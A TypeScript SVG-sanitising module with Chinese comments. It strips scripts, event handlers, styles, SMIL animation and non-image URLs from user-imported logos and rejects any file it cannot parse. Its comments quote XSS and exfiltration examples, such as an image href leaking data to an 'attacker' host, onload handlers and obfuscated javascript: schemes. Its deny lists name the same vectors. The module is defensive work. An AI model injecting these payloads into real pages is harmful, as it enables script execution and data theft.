/**
 * SVG 文本处理。
 *
 * 内置资产（`*.auto.svg`）与用户自己导入的 SVG 都要先过这里：
 * 前者需要去掉 BOM 与 XML 声明，后者还要额外清掉可执行内容——它会被内联进
 * `dangerouslySetInnerHTML`，内联的 SVG 里 `<script>` 是会真的跑起来的。
 */

/**
 * 去掉 BOM 与 `<?xml … ?>`，只保留 `<svg>` 本体。
 *
 * 直接塞进 `dangerouslySetInnerHTML` 时，BOM 会渲染成占位字符、XML 声明会变成注释节点，
 * 它们与真正的 `<svg>` 在同一行盒里排布，把标志挤出垂直居中。
 */
export function toInlineSvg(svg: string): string {
  return svg
    .replace(/^\uFEFF/, '')
    .replace(/<\?xml[\s\S]*?\?>/i, '')
    .trim();
}

/**
 * 可执行 / 会加载外部内容的元素：整棵子树丢掉。
 *
 * - `script`/`foreignObject`/`iframe`/`object`/`embed`：直接的执行面
 * - `style`：内联 CSS 可以用 `@import` 与 `url()` 把请求打到外网（数据外带），
 *   而 Logo 只需要几何与填充色，用不到样式表
 * - SMIL（`animate`/`set`/`animateColor`/`animateMotion`）：它们能改写父元素的
 *   `href`，等于把「一个安全的 href」在运行时换成 `javascript:`，事后校验无效
 */
const DROPPED_TAGS = new Set([
  'script',
  'foreignobject',
  'iframe',
  'object',
  'embed',
  'style',
  'animate',
  'set',
  'animatecolor',
  'animatemotion',
  'handler',
  'listener',
]);

/** 指向外部或可执行协议的属性名（小写） */
const URL_ATTRS = new Set([
  'href',
  'xlink:href',
  'src',
  'action',
  'formaction',
  'poster',
  'data',
  'target',
  'ping',
]);

/**
 * 只接受「不会发起外部请求、不会执行代码」的 URL。
 *
 * 白名单只有两项：`#fragment`（同文档引用，渐变/遮罩/`<use>` 全靠它）与位图
 * `data:` URL。以前这里还放行任意 `http(s)`：内联 SVG 里一个
 * `<image href="https://attacker/leak?d=…">` 就能在渲染导出预览时把信息外带，
 * 而 `img-src` 的 CSP 里正好写着 `https:`。自定义 Logo 不需要联网取图。
 */
function isSafeUrl(value: string): boolean {
  const raw = value.trim();
  if (raw === '' || raw.startsWith('#')) {
    return true;
  }
  // 去掉控制字符后再判协议：`java\tscript:` 这类写法浏览器仍会当成 javascript:
  const normalized = Array.from(raw)
    .filter((char) => char > ' ')
    .join('')
    .toLowerCase();
  return /^data:image\/(png|jpeg|jpg|webp|gif);base64,[a-z0-9+/=]+$/.test(normalized);
}

/** 递归清掉危险元素、事件属性、可执行 URL 与内联样式里的表达式 */
function scrub(node: Element) {
  for (const child of Array.from(node.children)) {
    if (DROPPED_TAGS.has(child.tagName.toLowerCase())) {
      child.remove();
      continue;
    }
    scrub(child);
  }

  for (const attr of Array.from(node.attributes)) {
    const name = attr.name.toLowerCase();
    if (name.startsWith('on')) {
      node.removeAttribute(attr.name);
      continue;
    }
    if (URL_ATTRS.has(name) && !isSafeUrl(attr.value)) {
      node.removeAttribute(attr.name);
      continue;
    }
    if (name === 'style') {
      const value = attr.value.toLowerCase();
      if (
        value.includes('javascript:') ||
        value.includes('expression(') ||
        value.includes('url(') ||
        value.includes('@import')
      ) {
        node.removeAttribute(attr.name);
      }
    }
  }
}

/** 用 DOM 解析器清洗；解析失败返回 null，交给调用方的兜底分支。 */
function scrubWithDom(svg: string): string | null {
  // SSR / 测试环境里没有 DOMParser
  if (typeof DOMParser === 'undefined') {
    return null;
  }

  const doc = new DOMParser().parseFromString(svg, 'image/svg+xml');
  if (doc.querySelector('parsererror')) {
    return null;
  }
  const root = doc.documentElement;
  if (root?.tagName.toLowerCase() !== 'svg') {
    return null;
  }

  scrub(root);
  return new XMLSerializer().serializeToString(root);
}

/**
 * 清理用户导入的 SVG，返回可安全内联的源码；判不清就返回 null。
 *
 * 只走 DOM 白名单这一条路：把 SVG 当 XML 解析，逐节点删掉危险元素与属性，再序列化。
 * 关键点是**失败即拒收**——以前解析失败会落到一条正则兜底上，而正则天生挡不住
 * 各种等价写法（`<svg/onload=…>`、未闭合的 `<script>`、`&#106;avascript:`）。
 * 返回 null 时调用方按 `<img>` 渲染同样的文件，肉眼没差别，但代码不在文档里执行。
 */
export function sanitizeCustomSvg(svg: string): string | null {
  const inline = toInlineSvg(svg);
  if (!/<svg[\s>]/i.test(inline)) {
    return null;
  }

  return scrubWithDom(inline);
}
